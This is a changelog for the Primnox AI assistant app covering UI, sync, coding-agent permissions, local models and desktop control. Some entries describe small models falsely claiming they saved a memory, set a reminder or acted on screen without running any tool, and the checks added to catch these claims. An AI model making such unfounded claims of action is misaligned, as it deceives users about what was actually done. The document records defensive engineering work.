- **Documents** have an outline, a reading time and **Present**, which turns the headings into slides.

### The drop is alive (2026-12-16)

- **Touch it:** it bulges towards the pointer, dents when pressed, stretches when pulled until a piece comes
  off in your hand, and takes it back. Five quick taps burst it; it gathers again.
- **It has moods,** each from something really happening: thinking, remembering, searching the web, running
  code, writing at the pace of the words, waiting for your answer, an error, a deleted chat. It sleeps after
  eleven and gets bored when left alone.
- **It is on Home, both sign-ins, Code's start page, About and at the foot of every chat.**

### Signing in (2026-12-16)

- **The web's sign-in** appears at once, says what each step is for, shows which email you are signing in
  with, has Show password, and counts down to a long enough new one. "Check your email" is a page of its own.
- **The desktop's** has no box round it: the drop and a welcome beside the form. A wrong password is
  explained above the button, not at the bottom of the page.
- **Settings:** every group in Account, Privacy and Advanced sits on the same kind of card.
- **Calendar:** a day with nothing on it offers to add an event.
- **The first reply on a new Windows install** no longer waits for the code sandbox to be set up. It could
  sit at "Gathering context" for over a minute.
- **With the sidebar folded,** Rename, Delete and Archived chats stay open. They used to vanish with the
  sidebar before you could use them.
- **The end of a chat stays in view** when a long message or files make the message box taller.
- **Projects:** start a new chat right inside one.
- **Lessons** keeps the Library's tabs, so there is a way back.
- **Memory and Help** are easier to read: one row per switch, and each guide's summary sits on its own card.
- **Settings on a phone:** buttons sit under the words, and the account card shows your whole address.

### More you can do in a chat (2026-12-16)

- **Your own commands.** Type / and pick words you saved (Settings › General › Your commands).
- **Change a reply:** Shorter, More detail or Simpler words, as a new version beside the old one.
- **Continue in a new chat** from any reply, with everything before it.
- **Tables** sort on a heading, copy into a spreadsheet and save as CSV.
- **Long chats** get a map of your questions at the side, and a line where the day changes.
- **Find in chat** and **Print or save as PDF** are in the chat's menu. A search result opens on the words.
- **Save to Library** keeps a reply as a document.
- **Projects on Primnox Web**, with their own instructions, sealed and synced. Drag a chat into one.
- The sidebar shows which chats are still replying and which have a new reply. Double-click a chat to
  rename it; archive several at once; archiving can be undone.
- **Text size** for chats, in Settings › Appearance.
- **Phones:** swipe to open and close the sidebar; install Primnox from Settings › About.
- **Faster long chats.** An 80-message chat opens about five times sooner, and finished messages are no
  longer redrawn while a new reply is written.
- Fixed: Primnox Web saved your instructions for every chat and never sent them; jumping to an older
  message in a long chat stopped short; the first message made the screen stutter; deleting a chat said
  its artifacts were kept when they are deleted with it.

### The interface, smoother (2026-12-16)

- **It moves.** The message box travels from home to the foot of the chat, the sidebar and screens
  glide instead of snapping, the open chat's highlight slides to the one you pick, words of a reply
  fade in as they arrive, and a light runs round the message box while one is written. All of it stops
  for anyone who asks for less motion.
- **Icons.** Copy, document, pin, unlocked, hidden, wand, cursor, speaker, picture and check are
  redrawn, and an icon makes one small move when you point at its button.
- **Phones and tablets.** Home puts the message box under your thumb; Library, the model card, dialogs
  and file names fit; everything pressed is at least 40px; a tablet has a button to open the sidebar.
- **Primnox Web shows only what it has.** Usage, projects, memory, tools, approvals and the engine's
  details are the desktop app's and no longer appear there.
- The files you send show with your message. Opening Library or Settings for the first time no longer
  shows half a second of black. Light mode's colours are no longer grey.
- Settings are cards with their switch beside them; deleting is red; a failed reply is calmer, with
  Retry beside it; menus, dialogs and fields share one soft shape.

Primnox Web:

- Web search for models on OpenRouter (the `openrouter:web_search` server tool): the model searches
  only when it needs to, up to 3 times a message, about $0.001 a search, and cites its sources. The
  reply shows a "Searched the web" step.
- Artifacts on the web, in the same card and panel as the desktop: the model writes a page,
  document, diagram, image or code file in its reply and it is converted into an artifact as it
  streams, so every model can make one, free ones included. Versions, restore, rename, copy, the
  page's own saved data, and sync to your other devices, all encrypted. None in incognito chats.
- Jev decides and Primnox routes. Jev (`typesafe/jev-1.14`, TypeSafe's decision model) says how hard
  each beta credit message is, whether it needs the web and whether something should be made; the
  app then picks from a fixed list (a quick model or a stronger one, each with backups). A chat stays
  on its model unless a message is clearly harder or simpler. Jev has 1.2 seconds: if it is slow or
  down the chat carries on as it was. Free models take over when the paid ones can't answer, and
  from 80% of a budget window. The Admin page shows where every reply went.
- Artifacts open by themselves every time, including when one is the last thing in a reply, and when a
  later message changes one. A whole page a model pastes as a code block becomes an artifact too. On a
  phone the panel's Close button stays on the screen.
- A chat is never lost quietly: one message too big to store no longer stops everything after it from
  saving, and a notice says when chats haven't been saved to the account yet.
- A reply left behind by a refresh or a closed tab ends with what had arrived and a Retry, instead of
  "Thinking…" for ever. Stop works from any tab or device. Replies that stall, end early, fail half-way
  or come back empty say so.
- Signing out forgets the key on this browser, signs the other tabs out too, and leaves no drafts for
  the next person.
- Back and Forward move between chats, and every chat has its own address.
- Search looks inside messages. "Edit in a new chat" and thumbs up or down work.
- Faster: the sign-in page no longer waits for the whole app, typing stays instant in long chats, and
  replies arrive smoothly rather than in lumps.
- Screens the web doesn't have (notes, projects, calendar, lessons, integrations, tuning, benchmark) are no
  longer offered. Errors are sentences, never raw text. Chemistry and algebra that start with a number
  show as maths.
- `qa/web`: stress tests that drive the real web app in real browsers against a local stand-in for
  sign-in, storage and models.
- An Admin page for admins and managers: overview numbers, people and invitations, per-person credit
  controls, an activity log, and (disclosed to testers) their chats.
- Roles: admin, manager and beta tester. Admins and managers get a People section in
  Settings › Account: everyone with an account, their role, sign-up and beta credit use. Managers
  add and remove beta testers; admins change any role. A role can be given before someone signs
  up. Every role gets beta credit; taking someone's last role away switches their credit off.
- "Forgot your secret?" on the password card emails a reset link (the same answer whether or not
  an account exists). The link opens a "Choose a new secret." card, then the app; an expired link
  says so. Chats stay: without a personal passphrase they don't depend on the password.
- Attach pictures, PDFs and text files to a chat (drop, paste or +), up to 20 MB each. Each file
  is encrypted in your browser before upload to a private Supabase Storage bucket that only you
  can reach; Primnox never holds a readable copy. The model sees pictures and PDFs as attachments
  (OpenRouter, Anthropic and Gemini formats) and text files as text. Files show in the chat's
  Context panel and in Library, as on desktop. A public bucket holds files meant for anyone with
  the link. Office files still need the desktop app.
- **Beta credit has 5-hour and weekly limits** on top of the monthly one
  ($0.15 per 5 hours, $0.40 per 7 days, rolling; $1 a month). The server reads
  each tester key's running total from OpenRouter (a number, never a message)
  every 2 minutes and after each chat sync, pauses the key while a window is
  spent and resumes it once that spend ages out (`web/server/src/tester-limits.ts`,
  migration 0006). Windows are per person, so a replacement key doesn't reset
  them, and no replacement is issued while paused. A refused reply says which
  limit and when it frees up; Settings › Account shows three usage bars.
  Enforcement lags by up to one check, so a tester can go a few cents over.
- **The desktop interface runs as Primnox Web** (`npm run dev:web` / `build:web`
  in `frontend/`). Its backend runs in the page (`frontend/src/web/`), answering
  the same routes the desktop backend does, so every interface change reaches
  the web build with no port. Phase 1: chats, streaming, stop, retry, drafts and
  model providers (add, test, list models) kept in the browser. Coding, desktop
  control, local models, OmniRoute, guides and the Privacy Mirror badge are left
  out of the web build. Sign-in, encryption and sync come next, then it replaces
  the old web interface.
- **Your own passphrase is optional.** Primnox Web signs in straight to your
  chats; they're still encrypted before they're saved. Settings, Privacy &
  Security turns on a passphrase only you know (with 24 recovery words), after
  which Primnox can't open them. Standard accounts keep their key in the
  browser, so a reload needs no key derivation.
- **Engine v2** (`frontend/src/web/engine`): one sealed, deflated row per chat
  and turn instead of an event per token batch; write-behind saving so the model
  answers first; an IndexedDB cache with incremental sync; lazy decryption
  (2,000 chats open in ~70 ms); a sealed live broadcast for other devices; an
  offline outbox. Server: PUT /records, GET /sync, per-person counters
  (migration 0005).
- **Phase 2, live:** Primnox Web signs in (the desktop's sign-in screen), opens
  the encrypted vault with a passphrase (24 recovery words on first run), and
  keeps chats and provider keys in the account, sealed in the browser. Chats,
  renames, pins, archives and deletes show on every device; other devices'
  replies stream in live. First-run testers get the capped beta key. Fixed on
  the way: a reload lost every earlier chat, and long histories replayed only
  their first 1000 events.
- **Batched streaming** in the old web client: a reply is sent to Render in a few
  background batches, not one awaited request per token.

Polish (from the Claude parity report and the design videos):

- **Export.** Privacy & Security has "Export all chats" (one Markdown file, with
  a progress bar) and Memory has an Export button.
- **Ctrl+K runs commands.** Type "export", "incognito", "sidebar" and Enter does
  it, next to the chats, files and settings it already found.
- **Diagrams** can be copied as an image. Long code blocks have Copy code at
  the bottom too. A turn stopped before any reply offers Try again. Image
  files in the Library show a thumbnail.
- **Sidebar.** The account row shows your first name; pinned chats stop at 20
  with Show more; rows are 32px. The sidebar folds to icons while Settings is
  open, and its toggle still works there.
- **One icon family.** The Code view's blocks drew Lucide icons; they now draw
  Fluent icons like the rest of the app.
- **Error prevention.** A new exam date in the past is refused.
- Typography and touch: balanced headings, replies avoid a lone last word,
  hairline avatar rings, no tap delay on controls.
- **Ask again with another model.** Beside the retry arrow on the newest reply,
  a menu lists your other saved models; the retry runs on the one you pick.
- **Long chats say so.** When the model reads a summary of the oldest messages
  to fit its window, the newest reply says "Earlier messages read as a summary".
- **Easier reading fonts are bundled.** Atkinson Hyperlegible (the default for
  this setting) and OpenDyslexic ship with the app and are fetched only when
  chosen; Verdana from your system is still an option.
- Home greeting in a light serif; an overflowing chat says what to do next.

Code:

- **New step icons.** Each kind of step now moves its own way, with no two
  alike: thinking is a wobbling drop, search lights up what the glass passes,
  edits insert a line, commands scroll output. Checks, the project map,
  schedules and MCP tools have icons of their own instead of borrowing one.
  Some follow the situation: one helper is dealt out, a few are reached for
  and many pull out at once; a new task list pulls out while one being worked
  through reorders; an MCP server plugs in on its first call, then blinks. A
  step a deny rule or hook stopped settles into a red shield, not a cross.
- **Race from the composer.** `/race make the parser faster` opens a dialog
  with the request filled in and the models picked for you (the one in use,
  then favourites; a local gateway with no key counts). It follows the
  attempts by itself while they work, shows what each changed, and keeps the
  one you choose. Reopening it in the same folder picks up an unfinished race.
  An attempt whose worktree was deleted now says so instead of "still
  working".
- **Search inside sessions.** Typing three or more letters in the sessions
  search also finds what was asked and answered inside them, with the
  matching line.
- Fixed: a hook from `.primnox/settings.json` was labelled
  `..primnox/settings.json`.
- **Project setup, in one place.** A dialog with tabs for rules and hooks, MCP
  servers, named agents, schedules, plugins, the instructions files (this
  project's and your own) and the session's worktree and cost. New slash
  commands open it at the right tab: `/hooks`, `/mcp`, `/agents`,
  `/schedules`, `/plugins`, `/memory`, `/worktree`, `/usage`. `/loop 15m run
  the tests until "ALL PASS"` schedules straight from the composer, and
  `/handoff` writes a note another session can carry on from. When a project
  brings allow rules, hooks or MCP servers that wait for approval, a banner
  says so when the session opens.
- **Permission rules and hooks.** A project (or you, for every project) can say
  `permissions.allow` / `deny` and `hooks` (`PreToolUse`, `PostToolUse`, `Stop`,
  `SessionStart`) in `.primnox/settings.json` or Claude Code's own
  `.claude/settings.json`. A deny rule always applies; an allow rule or a hook
  from a project's files waits for your approval, and waits again if the text
  changes. A hook that exits 2 blocks the call and tells the model why.
- **MCP servers.** Code sessions connect to the servers named in a project's
  `.mcp.json` (Claude Code's format, `${VAR}` expanded) or your own `mcp.json`
  in Primnox's data folder: programs over stdio, or services over Streamable
  HTTP. Their tools appear as `mcp__<server>__<tool>`, ask like any other in
  Ask mode, and follow your rules (`mcp__github` covers a whole server). A
  project's servers wait for your approval. A server that crashes, hangs or
  needs a key says so instead of stopping the session.
- **Your own `PRIMNOX.md`, for every project.** Kept in Primnox's data folder
  and read before the project's own file. `#` can write to it, and the
  project's file and yours can be read and saved whole.
- **Named agents.** `.primnox/agents/*.md` or `.claude/agents/*.md` (Claude
  Code's format: name, description, tools, then instructions), and your own in
  Primnox's data folder. The session hands one a task with `code_agent`. An
  agent with no tools line only looks; one given edits, commands or MCP tools
  goes through the same rules, hooks, plan mode and approval as the session.
- **Worktree sessions merge back.** A session in a worktree can merge its
  commits into the main folder's branch (refused with uncommitted work on
  either side; on a conflict nothing changes and the files are named), and
  remove the worktree, keeping unmerged branches unless told otherwise.
- **Schedules and watchers.** A Code session can repeat a prompt every so often
  ("run the tests every 15 minutes until they pass") or run it when files
  change (`src/**`), while Primnox is open: asked for in words (the model's
  `code_schedule`) or set from the session. A run never interrupts a busy
  session, waits for the last one to finish, and catches up once after
  Primnox was closed. `until` and `times` end it.
- **`primnox code`, headless.** `primnox code "fix the failing test" --mode
  edits -y` runs one prompt in a Code session for the current folder (or
  `-d`), prints the answer and exits with the turn's code; `-c` continues the
  folder's latest session; `--every 10m --until "ALL PASS" --times 8` loops.
  With no terminal to ask, edits and commands are refused unless `-y`.
- **Plugins.** Install a folder or a git URL in Claude Code's plugin layout
  (commands, agents, skills, hooks, `.mcp.json`); it arrives turned off, shows
  what it brings, and applies in every Code session once turned on. An update
  that changes its hooks or servers turns it off again.
- **Protected files always ask.** Writes to `.git` (any depth), settings and
  agent files, `.mcp.json`, CI workflows, editor tasks and secrets ask every
  time, whatever the mode or rules say.
- **A map of the project.** `code_map` lists each source file with the
  classes, functions and types it defines (Python, JS/TS, Go, Rust, Java, C#,
  Kotlin, Ruby, PHP, Markdown headings), so a small model finds things without
  reading folder after folder. Helpers use it too.
- **Find a past session.** Search every Code session's requests and replies,
  and see what one session cost in tokens, model calls and tool calls.
- **A model for helpers.** `helperModel` in your `code_settings.json` picks the
  model profile plain helpers look with (a local model to read, a stronger one
  to edit); a named agent's `model:` picks its own.
- **Race models.** One request, two to four model profiles, each in a worktree
  session of its own. Compare what each changed, keep one (committed and
  merged into the folder's branch), and the other attempts are removed.
- **`primnox review`.** Reviews the staged changes (or `--base main`) and
  exits 1 when the review says the commit should be blocked;
  `--install-hook` runs it before every `git commit`.

Appearance:

- **Five colour palettes.** Settings › Appearance › Colour: Lavender, Dusk,
  Mercury, Deep sea and Candlelight, in light and dark. Every fluid animation
  follows the one you pick: the loaders, the drop, the aurora, the thinking
  caret, the spinner, the mark and Study lessons. Switching fades across.
- **Brand text is easier to read in dark mode.** Links and selected items moved
  from 4.43:1 to 6.41:1 on cards in Lavender, and every palette is at least
  5.88:1.
- **The drop button's label passes AA.** Its gradient used to start at 2.79:1
  under the white label; both ends are now at least 4.5:1 in every palette.

Documentation:

- **`DESIGN.md` rewritten** for the interface that ships: Fluent v9 re-themed to
  the Primnox brand ramp, near-black layered surfaces, the fluid motion and loader
  language, and computed contrast figures. It described the retired "Tactical
  Telemetry" system before. Two contrast limits are called out in it, and the
  five-palette theme picker is listed as decided, not built.
- **`docs/ANIMATIONS.md` added:** one catalogue of every animation and loader in
  the app, with where each is used, its timing and its reduced-motion behaviour.
  It lists three reduced-motion gaps it found.
- `PRIMNOX_CONTEXT.md`, `EDIT_LOG.md` and `PRIMNOX_ISLAND_ROADMAP.md` are marked
  historical, with pointers to the current docs.

Both found by giving Ornith-1.5 9B everyday requests through the real app.

- **Your files are reachable from any request.** "how many screenshots did i take
  this month?" does not sound like desktop work, so the file tools were narrowed
  away with the window tools; the model tried the sandbox and said your files
  were out of reach. `list_folder`, `change_files` and `open_item` are now always
  offered. It answered 44, which is right.
- **A tool call missing one bracket is repaired, not refused.** A correct
  packing-list plan with a single `]` missing was refused twice and the reply
  ended with nothing done. Brackets are now balanced before a call is given up
  on. The arguments are still checked, and a file plan is still shown whole
  before it runs.

From running Gemma 4 E2B locally (research/e2b):

- **A memory save with nothing behind it is challenged.** Told "remember that
  ...", a small model can answer "got it, saved!" without calling `remember`,
  and the fact is gone with the chat. "I'll remember", "saved to memory" and
  "won't forget" now count as claims unless `remember` ran this turn. A bare
  "got it, saved" counts only when no tool ran at all. The claim is taken out
  and the model is told once to save it or say it did not. A denial, or a
  mention of an earlier save, is left alone.
- **A calendar change with nothing behind it is challenged too.** "I've added
  it to your calendar", "it's on your calendar" or "reminder set" now needs a
  calendar tool to have run this turn. The v0 app caught a fake reminder; 2.0
  did not check the calendar at all. Reading the calendar, a denial, or a
  mention of an earlier change is left alone.
- **Two chats share the local model.** Ollama answers one reply at a time
  unless told otherwise, and the second chat used to sit on "Thinking" with
  nothing happening. Primnox now sends Ollama no more requests than it has
  slots and holds the rest itself. A waiting reply says so, with the number
  ahead of it ("Waiting for the local model · 2 replies ahead"), and Stop still
  works while it waits. When Primnox starts Ollama itself it sets the slot count:
  Tuning's `models.ollama_parallel` (auto measures how many fit in VRAM, using
  Ollama's own placement report; each slot is its own KV cache on one shared
  copy of the weights). `models.ollama_kv_cache` can halve or quarter each
  slot's cache. An Ollama already running is never restarted; for that one set
  `OLLAMA_NUM_PARALLEL` yourself. Tested against a stand-in Ollama (two replies
  run together with two slots, the second waits with one); not yet timed on a
  real Gemma 4 E2B run.
- **The local model stays loaded.** Ollama unloaded it after 5 idle minutes, so
  the next reply waited for it to load again. It now stays for 30
  (`models.ollama_keep_alive_minutes`). The app also loads it at startup, at
  the context size turns use, so the first message does not wait either.
- **Thinking for local models is a setting.** `models.ollama_think`: 0 the
  model's own default (unchanged), 1 off, 2 on. On Gemma 4 E2B, off is the
  same accuracy and 1.6x faster (78.6% at 7.7 s vs 78.8% at 12.6 s a
  question). A model that cannot think is asked again without it.
- **Chat works off Windows again.** `open_item` imported the Windows-only
  window code at load time, so on Linux and macOS every turn failed on import
  and stayed queued. It is now skipped there, like the drawing tools.
- `scripts/setup_local_model.py` pulls Gemma 4 E2B and points the running app
  at it through its own API, thinking off. `--with-edits` builds
  `gemma4-e2b-w2w3` (the W2 + W3 weight edits) instead. That is not the default:
  with a good prompt the edits fix one thing and break two (research/e2b §25).
- **A reply says what it is waiting on, and for how long.** Before its first
  word, a reply always said "Thinking…", whatever the turn was doing, with no
  clock. A slow local model looked hung. It now names the stage ("Queued",
  "Gathering context", "Thinking", "Running a tool") and counts seconds,
  as the shared TurnBlock already did. A follow-up waiting behind a running
  reply used to show nothing under it; it now says "Queued…".

## 2.0.0-alpha refresh (2026-09-27)

Found by driving the installed 2.0.0-alpha and, once it existed, by the new
end-to-end harness (`python -m scripts.harness`, see `scripts/harness/README.md`).

### 🪟 Desktop shell
- **Window buttons work.** Minimise, maximise, close and double-click-to-maximise
  were refused: `core:default` grants only read-only window permissions.
- **One instance.** A second launch started another app whose backend killed the
  first one's (both want port 4109). `tauri-plugin-single-instance` now focuses
  the running window instead.
- **Menus have a surface.** Every menu, dropdown and popover rendered transparent:
  `packages/ui` resolved its own copy of Fluent, so portals could not see the
  theme. `resolve.dedupe` in `vite.config.ts` pins one copy of each shared library.
- Scrollbars follow the theme; the task chip no longer wraps or shows `0/0`;
  auto-granted permissions no longer render a card per call; Mission control
  no longer says "All clear" beside failed turns; "Record trace" works mid-turn.

### 🧪 Sandbox
- **Python runs in the packaged build.** `sys.executable` is the frozen backend,
  so every `run_python` popped a PyInstaller error dialog. `sandbox/interpreter.py`
  finds a real Python (override, bundled, then system).
- **pandas and matplotlib work.** Packages installed after the one-time ACL grant
  were unreadable in the AppContainer (pip moves files with their old DACL), and
  the container had no home directory. Grants now follow `site-packages` changes;
  matplotlib's config lives inside the container's own directory, and the home
  stays one the sandbox cannot reach.
- The library probe no longer caches a probe that never ran, and is keyed on the
  interpreter.

### 🧠 Memory and models
- **Web-bridge routes that forget are caught.** OmniRoute's `deepseek-web`
  forwards only the last message, so the chat lost everything before it.
  `models/memory_probe.py` probes web routes (and only web routes) once and folds
  the conversation into one message for a route that forgets. API and local
  models are sent exactly what they were before.
- **Honest errors.** An empty reply through OmniRoute names OmniRoute and its
  dashboard; a local model is no longer called "a model on this computer" when
  it is a gateway; a benched route says which one, why, and that it will be
  retried (it used to say "no provider configured"); a timeout is called a timeout.
- **Local models get time.** 600s per read and 900s per reply on this machine
  (was 120s/180s), so a 7B model on CPU is not cut off before its first token.
- **DeepSeek's DSML tool markup** (both shapes) is parsed and run, never shown.
- **OmniRoute starts without a console window** (`CREATE_NO_WINDOW`); a visible
  terminal used to pop over the app and kill the gateway when closed.

### 🔒 Privacy Mirror
- **The PII model loads in the packaged build** (`torch.distributed` was excluded,
  so it silently fell back to regex).
- App names (Spotify, Discord, Chrome…) are never scrubbed; `STATE` is gated at
  0.85; arithmetic (`2**20`) is no longer taken for an amount; a place label on
  half a word is rejected.

### 🤖 Computer use
- The desktop tools are offered for media and app-control requests ("play … in
  spotify", "use CUA", "pause the music") and for a "yes" that follows an offer.
- A window whose only accessible elements are its title bar is **blind**, so the
  model gets the screenshot fallback instead of an element list it cannot use.
- **A claimed action needs a tool behind it.** A reply saying a screen action or
  a note change happened when no tool did it is withdrawn, and the model is told
  once to do it or say it was not done.

### 🧰 Harness
`scripts/harness`: 29 scenarios across memory (12), computer use (6), notes and
calendar (2) and the sandbox (9), graded from ground truth — window state files,
notes read back, calendar entries, files the sandbox created, exact numbers.
Against the source build with qwen2.5:7b: everything passes except one sandbox
scenario the model gets wrong itself (it summed the primes below 10,000).

## 2.0.0-alpha.1 — 2026-09-27

The first update delivered by the in-app updater.

### 🖥️ Desktop control (still experimental)

- **You can see and stop it.** The screen edges glow while Primnox controls a
  window. Hold Esc, or press **Take back control** in the chat, to stop it at
  once. Control also ends when the reply finishes. Mouse and keyboard are held
  while it draws, so the two of you can't collide.
- **Fewer loops on small local models**, each cause measured and closed:
  - Chromium apps (Spotify, Discord, VS Code) build their tree lazily, so the
    first read is now retried once.
  - Invisible 0×0 controls, like Spotify's hidden browser address bar, are no
    longer offered.
  - A press says what it opened.
  - A search that misses says where the thing may be folded.
  - A control named where its ref belongs is accepted.
  - Re-reading without acting is pointed out.
- **Store apps start again.** The Cua Driver lists every packaged app as
  `…!App`, and Spotify's id is `…!Spotify`, so launching it failed. Windows' own
  registered id is used now.
- **New `open_item` tool.** It opens a web address in your browser, or a folder
  or document from your known folders in its usual app. It asks every time and
  never opens a program.
- **Quitting or updating clears the cursor at once.** Before, the Cua Driver's
  cursor stayed on screen for up to a minute.

### Fixed

- Answering Primnox's multiple-choice questions works in the shared UI (the test
  still expected the old send-as-message behaviour).

## 2.0.0-alpha — 2026-09-26

The first tester build of the new desktop app.

- **In-app updates.** Primnox checks `Primnox/public` at launch and every six
  hours, downloads new versions in the background, verifies them against its
  signing key, and shows **Update ready** in the title bar. That includes the
  sign-in screen, so a broken sign-in can still be fixed by an update.
  Installing waits for you. See `docs/releasing.md`.
- **Usage panel** in the title bar: replies, tokens and known cost, by model and
  by chat. Cost is never estimated: local models are free, and cloud cost is
  what the provider reported.
- **The packaged backend starts.** It runs without a console, and uvicorn's
  logging crashed on the missing `stdout` before the port opened, so every
  installed copy sat on "Waiting for the Primnox service". Its output now goes
  to `Documents\Primnox2\logs\backend.log`.

## Unreleased (2026-09-06)

### 🖥️ Computer Use — restored, and the five faults that were hiding under it

The subsystem was not in this build: `tools/runtime.py` imported a `computer`
package that did not exist, so `COMPUTER_USE` was `False` and no desktop tool
was ever registered. The implementation was recovered from an orphaned commit
(`fd32777`, reachable only through the reflog after a `filter-branch`) —
15 service modules, the tool registrations, `ComputerBlock`, and ~4,800 lines
of tests. Every integration hook had been left in place, so this was a
leaf-file restore rather than a merge, and needed **zero** changes to the
wiring.

What the restore then exposed, in the order it bit:

- **COM was never initialised on worker threads.** `_ensure_uia()` guarded the
  module-level settings and the per-thread COM init behind one flag, and left
  COM to a lazy initialisation `uiautomation` does not perform. Whichever
  thread ran the first read got COM for free from an earlier import; every
  other pool thread got `WinError -2147221008`. It presented as a *random*
  tool failure and is not random — it is first-read-wins. Tests missed it
  because they read from the main thread; the new ones run their probe in a
  subprocess, and one asserts the failure returns when the guard is removed.
- **`focus="desktop"` hid the tools the prompt mandates.** The narrowing was an
  allowlist, so opening a control session removed `ask_user`, `remember`,
  `recall_memory` and `recall_conversation` — three of which the system prompt
  gives standing instructions to call, alongside "do not invent tool names".
  With no way to recall what it had tried and no way to ask which window was
  meant, the model reissued the same call until the step budget ended the turn.
- **`sessions.current()` rejected a title.** `control_window` accepts one; the
  session lookup did not. So a grant issued for Arc was followed by
  `read_window` reporting *"Currently controlled: Claude"* — true, useless, and
  pointing away from the fix. The refusal now says what to do.
- **A tool call cut off inside its closing tag was discarded.** Generation
  stopping at `</` left a body ending `}
</`, which failed `json.loads`, so
  `_unterminated` refused a call that was otherwise perfect. From outside this
  is indistinguishable from a model that cannot emit tool calls. Recovering it
  took the same prompt from **0 tool calls to 2**. Only a prefix of `</tool>`
  is stripped — truncated JSON and a model mid-sentence still fail.
- **A blind window was summarised as a count.** `read 0 elements` reads as a
  transient failure, so the model re-controlled and re-read forever. A window
  with no accessibility provider is a *successful* read of something with
  nothing in it, and now says so.

### 🔌 Cua Driver as a second execution backend

`computer/cua_driver.py` (transport) and `computer/cua.py` (adapter), modelled
on the existing `chromium.py`: same pattern-getter interface, so `actions.py`
was not touched. Refs are `c1@7`, sharing one generation counter with `e*` and
`p*`.

- Selectable via `PRIMNOX_COMPUTER_BACKEND=auto|cua|native`. Added because
  "wired in" was true and useless — as a blind-window fallback the driver was
  reachable only for windows exposing no accessibility data at all, and
  measured against a live desktop the only ones that qualify are cua-driver's
  own cursor overlays. A route nobody can select is not a route.
- Element identity is index-then-ordinal, with the label demoted to a
  confirming signal. A Win32 EDIT publishes its contents as its UIA Name, so a
  successful `SetValue` renames the element the verifier is about to read back;
  keying on the label reported `Stale` for writes that had landed.
- `cua-driver call` exits 0 on failure and explains itself in prose, so whether
  stdout parses as JSON *is* the error protocol. `Unavailable` and
  `DriverError` are kept apart because the first means "use the other backend".

### 🧠 Session memory

Nearly half of everything recorded as an established decision was the
assistant's own filler, replayed into every later prompt as settled ground.

- `I'll help you ...` (offer) and `I'll explain / draw / turn this into ...`
  (narration) are no longer harvested as decisions. The line is the object: an
  explanation *is* the reply; `I'll extend DocumentLoader.java` names something
  that exists afterwards.
- Runtime identifiers are no longer entities. Every `list_windows` call was
  turning **every window handle on the desktop** into a tracked node, alongside
  result-store keys and element refs.
- Icon-font glyphs are rejected — both a real private-use codepoint and its
  escaped text form, which is what actually reached the working set.
- The block is omitted entirely when there are no decisions and fewer than
  three entities. A heading promising settled ground over two passing nouns
  costs tokens and asserts something untrue.

### 🧵 Context assembly

- History could open on an **answer with no question**. Rows are selected
  newest-first and assistant-before-user, so the budget cut could land between
  a reply and the request it answered; reversed, the oldest message the model
  received was 1,164 characters of assistant text replying to nothing. An
  incomplete oldest turn is now dropped whole.

### 🔒 Safety

- The approval card warns when the model's stated reason names a **different
  window** than the one being granted. Observed live: a reason reading
  *"Reliability Monitor window identified from list_windows results"* directly
  above *"Control (343) … - YouTube - Opera"*. Both lines true; the
  juxtaposition is the hazard. A warning rather than a refusal — the model
  often describes intent rather than a target.

### 🧪 Tests & tooling

- `pytest.ini` adds a `computer` marker, deselected by default, and
  `conftest.py` refuses to *collect* those files when `win32api` is absent so a
  CI runner without pywin32 never turns a missing import into a collection
  error.
- New: `scripts/bench_desktop_e2e.py` — a real model, through the real
  `parse_call` / `execute` / `format_result` loop, against a real window, with
  the verdict read back through UIA independently of what the model claimed.
- `requirements.txt` finally lists `pywin32`, `uiautomation`, `comtypes`,
  `Pillow` and `mss`. They had never been declared, so the subsystem worked on
  exactly one machine and silently did not exist anywhere else.

## v1.2.0-beta (2026-08-07)

### 🏝️ Dynamic Island
- Fixed the island overlapping page headers when it's visible — the header now yields a `mt-24` when the island is on screen instead of sitting under it.
- Fixed the island's own window never picking up theme changes made in Settings: it renders in a separate window that never mounts `useTheme()`, so the cross-window `storage` sync now runs unconditionally from `main.tsx` (`installThemeSync()`) instead of only inside the hook.

### 🧠 Memory
- Fixed unscoped dedup (`add_memory` compared against the last 50 memories regardless of category) — now scoped per-category.
- Added real staleness: `mark_stale_memories()` flags memories older than 30 days, run from the existing cleanup pass; `list_memories()` filters them in SQL instead of recomputing age on every read.
- Removed a dead `extract_memories_from_text()` function.
- `memory_updated` no longer pops a toast — memory now updates silently in the background, matching the "stays local, out of your way" personality.

### 🔍 Project-Aware Error Detection
- New `project_context.py`: resolves the actual project (path, git branch/status, stack, key files) behind whatever IDE window is focused, entirely locally — no LLM calls.
- Error-detection prompts are now scoped to that project instead of flagging unrelated errors from other open windows.
- Fixed an unbounded directory walk that could hang the feed thread when scanning a candidate project folder with no matching file.
- Fixed `resolve_project()` guessing the IDE's own install directory as "the project" when no workspace was confirmed — it now correctly returns nothing rather than a wrong guess.
- Two-stage detection is now gated on model confidence and deduplicated by a fingerprint of the error text, so the same recurring error doesn't re-trigger a vision call every poll.

### 🩹 Logging
- Fixed duplicate log entries: `RotatingFileHandler` calls a formatter's `format()` twice per record (once to check rollover size, once to write), and the old `JsonFormatter` had a side effect in `format()` that ran both times. The side effect now lives in a dedicated `BufferHandler.emit()`, called exactly once per record.

### 🛡️ Privacy
- Added a scrub indicator to chat: a "N scrubbed" pill next to the send hint, expandable to show each original → placeholder pair for the current cloud message. The data was already flowing over the `privacy_scrub` event — this just surfaces it.

### 📋 Smart Paste
- Now tries a local model (`qwen2.5:0.5b` via Ollama) first, falling back to the cloud model only if Ollama isn't reachable. Backed by a circuit breaker on `think_local()` so a dead local endpoint doesn't add a timeout to every paste for 30 seconds after the first failure.

### 🎨 Copy & Personality
- Reworded empty states and toasts across chat, notes, and memory to match Primnox's voice instead of generic app copy ("Right, what are we doing?", "Nothing here yet", "can't do that one yet", "backed up, encrypted").
- Dashboard stat tiles trimmed from a 4-tile Tasks/Notes/Memories/Skills grid down to a single Tasks/Notes row.

## v0.1.1 (2026-07-01)

### 🔒 Privacy Mirror — Reversible PII Scrubbing
- Replaced the old one-way redaction with a reversible pseudonymizer: detected PII is swapped for stable `§LABEL_n§` placeholders before a request leaves the device and rehydrated in the reply, so you read real names while the cloud only ever sees de-identified text.
- **Cloud-boundary gating** — scrubbing runs *only* on cloud routes (Groq / OpenAI / Anthropic / Gemini). Local models (Ollama, llama.cpp) receive raw text untouched, since nothing leaves the machine.
- Ships a fp16-packed DeBERTa PII model (`ai4privacy` fine-tune) inside the app, resolved from the PyInstaller bundle / exe dir / `backend/models/pii` and upcast to fp32 on CPU for correctness. Reuses the torch already bundled for YOLO, so the net cost is ~480 MB.
